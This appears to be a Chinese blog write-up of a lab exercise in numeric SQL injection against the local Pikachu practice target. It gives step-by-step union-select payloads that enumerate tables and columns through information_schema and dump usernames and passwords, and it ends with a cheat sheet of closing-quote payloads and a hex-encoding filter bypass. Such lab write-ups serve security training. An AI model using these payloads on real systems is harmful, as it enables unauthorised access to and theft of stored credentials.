---
title: Pikachu SQL 注入（数字型）
date: 2026-12-05 21:40:00
tags:
  - Pikachu
  - SQL注入
  - union select
  - information_schema
categories:
  - 网络渗透
  - Pikachu实验
  - SQL注入
---

## 1. 观察页面，建立基线

下拉框里只有一个能选的输入框，限制输入。

选择 `1` 提交：

{% asset_img 01.png %}
*图 1　选 1 之后的正常回显*

## 2. 在 Burp 里改请求

Burp → Proxy → HTTP history，找到 `POST /pikachu/vul/sqli/sqli_id.php`，右键 → Send to Repeater，切到 Repeater 标签。

把 `id=1` 改成 `id=1 or 1=1`：

{% asset_img 02.png %}
*图 2　id=1 or 1=1 返回了全部行*

返回了其他行的信息。

同时把 `id=1` 改成 `id='1 or 1=1'`：

{% asset_img 03.png %}
*图 3　加引号后只返回 1 行*

这是 MySQL 的隐式转换：`id` 是整数列，你拿字符串去比，MySQL 会自动把它转成数字 —— 取开头能读成数字的部分，`'1 or 1=1'` 转出来就是 `1`，因此只返回 1 行。

**说明是数字型的注入。**

## 3. 确认输入进 SQL（确认能控制条件）

把 `id=1` 改成 `id=1 and 1=2`：

{% asset_img 04.png %}
*图 4　and 1=2 让结果为空*

返回「您输入的 user id 不存在，请重新输入！」

**==> 确认能控制条件，这是注入能拿数据的前提。**

## 4. 猜列数

改为 `id=1 order by 2`：

{% asset_img 05.png %}
*图 5　order by 2 正常*

改为 `id=1 order by 3`：

{% asset_img 06.png %}
*图 6　order by 3 报错*

**有两列。**

## 5. 用 union 找「回显位」

```
id=1 union select 1,2
```

{% asset_img 07.png %}
*图 7　1 和 2 出现在页面上*

页面按位置取数据，不看列名 —— 所以能把任意数据塞进任意位置。

## 6. 拿表名、列名

### 6.1 环境确认

先确认数据库：

```
id=1 union select 1,database()
```

{% asset_img 08.png %}
*图 8　当前数据库名*

看数据库的版本：

```
id=1 union select 1,version()
```

{% asset_img 09.png %}
*图 9　数据库版本*

MySQL 自带的库：`information_schema`。

数据库账号权限：

```
id=1 union select 1,user()
```

{% asset_img 10.png %}
*图 10　当前数据库账号*

root 管理员权限。

### 6.2 拿表名

```
id=1 union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()
```

- `database()` 指的就是当前数据库 `pikachu`，能用函数就别硬写字符串。
- `group_concat` 把 5 行拼成 1 行、逗号分隔。
- `information_schema` 是 MySQL 自带的一本「数据字典」：一个专门记录「别的库里有什么」的库。MySQL 中 schema 和 database 是同一个东西。

{% asset_img 11.png %}
*图 11　当前库里的所有表*

密码所在的表名：`users`。

### 6.3 拿列名

```
id=1 union select 1,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema=database()
```

{% asset_img 12.png %}
*图 12　users 表的所有列*

`users` 中的列名：`id`、`username`、`password`、`level`。

## 7. 把回显位换成真正想要的数据

```
id=1 union select username,password from users
```

{% asset_img 13.png %}
*图 13　账号与密码明文*

## 8. 总结

五步固定顺序：

1. 先按注入点形状挑闭合方式
2. 布尔测试确认能控制条件
3. `order by` 量列数
4. `union select 1,2,...` 找位置
5. 四条取数命令按库 → 表 → 列 → 数据的顺序发

### 8.1 闭合方式速查

以 `id` 参数为例：

| 源码写法 | payload 开头 |
|---|---|
| `where id=$id` | `id=1 or 1=1` |
| `where id='$id'` | `id=1' or 1=1-- -` |
| `where name="$id"` | `id=1" or 1=1-- -` |
| `where id=($id)` | `id=1) or 1=1-- -` |
| `where id=('$id')` | `id=1') or 1=1-- -` |
| `like '%$id%'` | `id=1%' and 1=1-- -` |

### 8.2 取数速查

```sql
-- 库名
1 union select 1,database()

-- 表名
1 union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()

-- 列名
1 union select 1,group_concat(column_name) from information_schema.columns where table_name=0x7573657273 and table_schema=database()
-- 引号被过滤时用十六进制，0x7573657273 就是 users

-- 数据
1 union select username,password from users

-- 多字段拼接（一个回显位塞两列）
1 union select 1,group_concat(username,0x3a,password) from users
```

> 本文实验仅在自己的本地 Pikachu 靶场中进行。
